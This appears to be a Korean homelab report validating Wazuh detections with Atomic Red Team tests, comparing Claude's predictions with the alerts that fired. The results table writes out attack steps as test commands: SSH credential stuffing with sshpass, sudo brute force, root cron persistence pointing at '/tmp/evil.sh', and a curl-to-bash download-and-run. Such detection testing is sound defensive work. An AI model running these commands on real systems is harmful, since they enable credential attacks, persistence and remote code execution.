# Atomic Red Team Linux 재검증 (2026-12)

- 설계: `../docs/superpowers/specs/2026-12-13-atomic-revalidation-design.md` · 실행 계획: `../docs/superpowers/plans/2026-12-13-atomic-revalidation.md`
- 대상: 업무망 웹 서버 `target-web` (10.10.10.20, Ubuntu 22.04.5, Wazuh 에이전트 4.14.11, 그룹 `web-servers`)
- 원칙: **예측은 실행 전에 적고 고치지 않는다.** 미탐도 그대로 기록한다. 수집 설정·룰은 이번에 바꾸지 않는다.
- 시각은 모두 UTC.

## 1. 환경

| 항목 | 값 | 확인 |
|---|---|---|
| 스냅샷 | `before-atomic` (2026-12-13, **VM을 끈 상태**에서 생성). 처음 시도한 라이브 스냅샷은 90%에서 41분 멈춰(게스트 무응답) 강제 종료 후 다시 찍음 | `VBoxManage snapshot target-web list` |
| target-web sudo | 비밀번호 필요 → 시험 중에만 임시 NOPASSWD(`/etc/sudoers.d/99-atomic-temp`), 스냅샷 복원으로 제거 | `sudo -n true` |
| 에이전트 수집(auth.log·syslog) | 파일이 아니라 **journald**로 수집(`<location>journald</location>`) — sshd·sudo·cron 메시지가 여기로 들어옴. 그 밖에 nginx 로그·dpkg.log | `/var/ossec/etc/ossec.conf` localfile |
| 에이전트 FIM `/etc` 주기 | `/etc,/usr/bin,/usr/sbin`·`/bin,/sbin,/boot` 를 **43200초(12시간) 주기** 검사, `scan_on_start` yes(부팅 때 1회). 실시간 감시는 그룹 설정의 `/var/www/html`뿐 | 同 syscheck |
| 룰 100110(방화벽 차단 → Wazuh) 동작 | **동작함** — 2026-12-14 05:43:17 UTC target-web에서 `curl -m 5 http://example.com:8080`(타임아웃 rc=28) → 05:43:23~25 UTC 100110(L5) 3건, 10.10.10.20 → 104.20.23[.]154·172.66.147[.]243 :8080 tcp | `alerts.json` rule.id 100110 |
| 경보 조회 | Wazuh 서버 `soc` 계정에 homelab 키 임시 등록 + `wazuh` 그룹 임시 추가 → `alerts.json` 직접 읽기. 시험 후 되돌림 | `id`, `ls -l alerts.json` |
| 시계 | target-web·노트북 오차 0초(05:07 UTC 측정). NTP는 미동기 — 방화벽이 UDP 123을 허용하지 않음(C5는 53·80·443만) | `date -u` 비교, `timedatectl` |
| PowerShell | **7.7.1** (deb 7.7.1-1) — Microsoft Learn "Install PowerShell on Ubuntu"(2026-09-09 갱신본)의 Microsoft 패키지 저장소 절차 | `pwsh --version` |
| Invoke-AtomicRedTeam | 모듈 **2.1.0**, `Install-AtomicRedTeam -getAtomics -InstallPath /opt/AtomicRedTeam` (root로 실행하므로 /opt) | `(Get-Module Invoke-AtomicRedTeam).Version` |
| atomics 버전 | `redcanaryco/atomic-red-team` master `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6` (2026-11-06T23:36:18Z, 2026-12-13 조회). 설치된 atomics 파일 시각 2026-11-06 15:36:18(UTC−8 기준 압축 시각) = 같은 커밋 | GitHub API · `ls --full-time` |

## 2. 예측 근거로 쓴 Wazuh 기본 룰 (v4.14.1 룰셋 원문, 2026-12-13 확인)

| 룰 | 레벨 | 설명 | 조건 |
|---|:-:|---|---|
| 5710 | 5 | sshd: 존재하지 않는 사용자로 로그인 시도 | `invalid user` |
| 5712 | 10 | sshd: 무차별 대입(존재하지 않는 사용자) | 5710이 120초 안에 8번 |
| 5760 | 5 | sshd: 인증 실패 | `Failed password` 등 |
| 5763 | 10 | sshd: 무차별 대입(인증 실패) | 5760이 120초 안에 8번 |
| 5401 | 5 | sudo 실패 | `incorrect password attempt` |
| 5404 | 10 | sudo 3회 실패 | `3 incorrect password attempts` |
| 5402 | 3 | root로 sudo 성공 | `; USER=root ; COMMAND=` |
| 5403 | 4 | 처음 sudo를 쓴 사용자 | 최초 발생 |
| 2832 | 5 | crontab 변경 | crond/crontab 로그 `REPLACE` |
| 2833 | 8 | root crontab 변경 (T1053.003) | `REPLACE (root)` |
| 554 / 550 / 553 | 5 / 7 / 7 | FIM 파일 추가 / 변경 / 삭제 | syscheck |

출처: `wazuh/wazuh` 태그 v4.14.1 `ruleset/rules/` — 0095-sshd_rules.xml, 0020-syslog_rules.xml(sudo·cron), 0015-ossec_rules.xml. 에이전트·매니저는 4.14.11이라 룰셋이 조금 다를 수 있음(미검증).

## 3. 테스트와 결과

> "실행 명령"은 Atomic YAML 기준이고, 실행 직전 `-ShowDetails` 출력과 대조해 다르면 고친다.
> Claude 예측은 2026-12-13 실행 전에 작성. "복습 메모" 칸은 실행 후 공부하면서 채운다(어느 단계 — 흔적·수집·룰 — 에서 예측이 맞거나 틀렸는지).

| # | 기법 · 테스트 (GUID) | 변형 | 실행 명령 | Claude 예측 | 복습 메모 | 실행 시각 | 실제 경보 | 판정 | 미탐 원인 |
|:-:|---|---|---|---|---|---|---|---|---|
| 1 | T1110.004 SSH Credential Stuffing From Linux (4f08197a) | 기본(`localhost`) | `cp …/credstuffuserpass.txt /tmp/` → 482줄(root 79줄)마다 `sshpass -p <pw> ssh -o StrictHostKeyChecking=no <user>@localhost`. sshpass 사전설치 | 대부분 없는 사용자 → **5710 다수 + 5712**. `root` 줄은 5760, 8회 넘으면 5763. 단 auth.log를 수집하지 않으면 전부 미탐 | | 05:48:32~05:50:36 UTC | **5710 ×145**, **5712 ×4**(L10 brute force), **5503 ×66**(PAM 실패), **5551 ×9**(L10 PAM 다발) | **탐지** | 예측 중 root의 5760/5763은 **안 나옴** — `Failed password for root` 로그가 없음. root 대상 시도가 어느 룰로 집계됐는지는 확인하지 못함(5710은 없는 계정용이라 root에는 해당하지 않음. PAM 실패 5503·5551일 수 있으나 추정). 원본 sshd 로그 확인 필요. journald 수집으로 탐지됨 |
| 2 | T1110.001 SUDO Brute Force - Debian (ba1bf0b6) | 기본 | root로 `useradd -G sudo … art` → `art`로 GitHub `sudo_bruteforce.sh` 실행(비밀번호 5개를 `sudo -S`로 시도, 4번째 `password123`이 정답) | 실패 3회 → **5401 ×3**(호출마다 1회 실패라 5404는 안 날 것), 성공 → **5402 + 5403**. 사용자 추가 경보는 룰 미확인 | | 05:53:55~05:54:16 UTC | **5401 ×3**, **5403 ×1**(첫 sudo), **5402**(password123 성공), **5901 ×1**(그룹 추가)+**5902 ×1**(사용자 추가) | **탐지** | 예측 일치(5404 안 남 ✓). "룰 미확인"이던 useradd는 **5901·5902**로 확인. ※같은 창에 5710 ×78 등 비존재 SSH 로그인 경보가 섞여 나옴 — 원인 미확인(복습 시 재확인) |
| 3① | T1070.004 Delete a single file (562d737f) | 기본(`/tmp/victim-files/`) | `rm -f /tmp/victim-files/T1070.004-test.txt` | **미탐**(`/tmp`는 FIM 감시 밖) | | 05:57:04~05:57:09 UTC | FIM 경보 없음(victim-files 매치는 sudo 로그 1건뿐) | **미탐(예측대로)** | `/tmp`가 syscheck 감시 경로 아님 |
| 3② | 同 | `/var/www/html/atomic-t1070/` | 사전 조건으로 파일 생성 → `rm -f …` | 생성 **554**, 삭제 **553**(실시간 감시 경로) | | 생성 05:58:13 / 삭제 05:58:42 UTC | **554**(added, 05:58:23) + **553 L7**(deleted, 05:58:47) | **탐지(예측대로)** | — |
| 4 | T1070.004 Overwrite and delete with shred (039b4b10) | `/var/www/html/atomic-shred.txt` | `shred -u /var/www/html/atomic-shred.txt` | 생성 554, 덮어쓰기 550(나올 수도, 삭제가 빨라 놓칠 수도), 삭제 **553** | | 생성 06:01:09 / shred 06:01:37 UTC | **554**(added, 06:01:19) + **553 L7**(deleted, 06:01:42) | **탐지(예측대로)** | 550(수정)은 안 나옴 — 사전조건 파일이 0바이트라 내용 변경 이벤트 없음(추정) |
| 5 | T1053.003 Add script to /etc/cron.d (078e69eb) | 기본 | `echo "…" > /etc/cron.d/persistevil` | 즉시 경보 **없음**(crontab 명령을 안 써 2832 안 남, `/etc`는 주기 검사). 즉시 검사 시 554 | | 06:04:03 UTC, 재스캔 06:06:59~06:07:09 | 1차: 2분 내 없음, 에이전트 재시작 후에도 없음 / **재시험(06:45 생성 → 매니저 `agent_control -r -u 002`) → 554 L5(06:47:03)**, 삭제 후 재검사 → **553 L7(06:49:55)** | **지연 탐지** (정기 검사 시점에 잡힘, 최대 12h) | 예측 **전부 맞음**(즉시 없음 / 검사 시 554). 1차에서 554가 없던 건 '즉시 검사'를 에이전트 재시작으로 대신했기 때문 — 시작 시 스캔은 기준선 생성이라 신규 파일 경보를 내지 않음(재시험으로 확인). 재시험은 Atomic 제거 후라 같은 경로·같은 형식의 파일을 수동 생성(`sudo tee`) |
| 6 | T1053.003 Replace crontab with referenced file (435057fb) | 기본 | `crontab -l > /tmp/notevil` → `echo "* * * * * /tmp/evil.sh" > /tmp/persistevil && crontab /tmp/persistevil` | root로 실행하면 **2832 + 2833**. syslog를 수집하지 않으면 미탐 | | 06:11:53 UTC | **2833 L8 ×1**(Root's crontab entry changed, 06:11:58) | **탐지** | 2832는 안 남 — root 전용 자식 룰 2833이 더 구체적이라 그것만 발생(정상). journald로 crontab 메시지 수집 확인 |
| 7① | T1105 Linux Download File and Run (bdc373c5) | 기본(GitHub raw, 443) | `curl -sO <atomic.sh URL>; chmod +x atomic.sh \| bash atomic.sh` — `atomic.sh`는 "Hello From Atomic Red Team" 출력만 함 | **미탐**(443 허용, 프로세스 감사(auditd) 없음) | | 06:15:01 UTC | 다운로드·실행 관련 경보 **없음**(sshd 성공 로그만) | **미탐(예측대로)** | 443 아웃바운드 허용 + 프로세스 실행 감사(auditd) 없음 |
| 7② | 同 | `http://example.com:8080/atomic.sh` | 같은 명령, URL만 변경 | 다운로드 실패, OPNsense 차단 로그 → **100110**(Task 1에서 동작 확인 시) | | 06:15:22 UTC | **100110 L5 ×7**(OPNsense block 10.10.10.20 → example.com[172.66.147[.]243]:8080 tcp, 06:15:31~06:16:36) | **탐지(예측대로)** | — |

## 4. 요약

2026-12-14 실행(모든 시각 UTC). 기법 5개(하위 기법 기준)·테스트 7개를 9회 실행. 실행 기록은 [`atomic-execution-log-2026-12-14.csv`](atomic-execution-log-2026-12-14.csv), 결과 표의 시각은 명령을 시작한 때라 CSV 기록보다 2~4초 빠르다.

- **즉시 탐지 6 / 지연 탐지 1 / 미탐 2** (미탐 2건은 모두 예측대로의 설계상 공백)
- 탐지: #1(SSH 크리덴셜 스터핑 → 5710·5712·5503·5551), #2(sudo brute force → 5401·5402·5403·5901·5902), #3②·#4(실시간 FIM 경로 파일 생성·삭제 → 554·553), #6(crontab 교체 → 2833), #7②(차단 포트 다운로드 → 100110)
- 지연 탐지: #5(`/etc/cron.d` 추가 → 정기 검사 때 554, 최대 12시간 지연)
- 미탐: #3①·#7①은 **예측대로의 설계상 공백**(`/tmp`는 FIM 밖 / 443 아웃바운드 허용 + 프로세스 감사 없음).

**예측 대비 주요 차이**
- #5: 2분 안에는 경보가 없었고(주기 검사 12h, 예측대로), 에이전트 재시작 후에도 554가 없었다. 처음에는 원인을 `alert_new_files` 미설정으로 적었으나 **틀린 설명이라 정정**(2026-12-14): Wazuh 문서상 `alert_new_files`는 기본값 yes이고 3.12 미만 에이전트에만 적용된다(이 랩은 4.14.11). 또 문서는 "Syscheck always runs a scan when it starts, to create the baseline"라고 하므로, 재시작 스캔은 기준선을 새로 만드는 스캔일 수 있다. **재시험으로 확인(2026-12-14 06:45~06:50 UTC):** 기준선 스캔이 끝난 뒤 파일을 만들고, 재시작 없이 매니저에서 `agent_control -r -u 002`로 검사 → 554(06:47:03). 삭제 후 같은 방법 → 553(06:49:55). 즉 설정 문제가 아니라 **검사 시점 문제**였다.
  - 근거: [Wazuh syscheck 레퍼런스](https://documentation.wazuh.com/current/user-manual/reference/ossec-conf/syscheck.html) (`alert_new_files`·`scan_on_start` 항목)
- #1: root 대상 `Failed password`(5760/5763)가 안 나옴 — root 대상 시도가 어느 룰로 집계됐는지는 확인하지 못함(5710은 없는 계정용이라 root에는 해당하지 않음. PAM 실패 5503·5551일 수 있으나 추정). 원본 sshd 로그 확인 필요(2026-12-23 정정: 처음에는 "5710 계열로 집계"라고 적었음).
- #2: 실행 전 "룰 미확인"이던 사용자/그룹 추가가 **5901·5902**로 확인됨.
- #6: 예측한 2832 대신 더 구체적인 root 전용 룰 2833만 발생(정상 동작).

**환경 메모:** 수집은 journald 경유(sshd·sudo·cron 포함) → 호스트 기반 로그 공격은 수집 단계에서 막히지 않음. 네트워크 기반 탐지는 OPNsense 차단 로그(100110)에 의존.

## 5. 배운 점

> 복습용. "복습 메모" 칸(단계별 예측 적중 여부)과 함께 공부하면서 채운다.

1. **FIM의 realtime vs 주기 검사는 탐지 시점이 다르다.** 웹 루트(realtime)는 몇 초 만에 554·553이 왔고, `/etc`(12시간 주기)는 2분 안에 아무것도 오지 않았다. 재시험에서 `/etc/cron.d`도 검사만 돌면 554·553이 정상으로 나왔다. 공백은 '못 잡음'이 아니라 **최대 12시간 지연** — 그동안 cron 지속성은 실행될 수 있다(`*/5` 작업이면 약 144회).
2. **검증 방법이 결론을 오염시킬 수 있다.** "즉시 검사"를 에이전트 재시작으로 대신했더니, 재시작이 기준선을 새로 만드는 동작이라 결과를 판정할 수 없었다. 처음엔 이를 설정 문제(`alert_new_files`)로 잘못 설명했고, 공식 문서 대조 → 계획대로의 방법(`agent_control -r`)으로 재시험해 정정했다. 원인은 실험으로 확인하기 전까지 "추정"으로 적어야 한다.
3. **호스트 로그 탐지는 수집 경로(journald)에 전적으로 의존.** sshd·sudo·crontab이 모두 journald로 들어와 탐지됨. 파일 기반 수집만 가정하면 안 됨.
4. **프로세스 실행 감사(auditd/execve)가 없어 다운로드-실행(T1105 443)은 못 잡는다.** 네트워크 계층(방화벽 차단 로그)이 유일한 방어선이었음(#7).
5. **룰 특정성:** 같은 사건에 일반 룰과 전용 자식 룰이 겹치면 더 구체적인 것만 발생(2833, 5712). 예측 때 "A+B 둘 다"로 적으면 틀릴 수 있음.
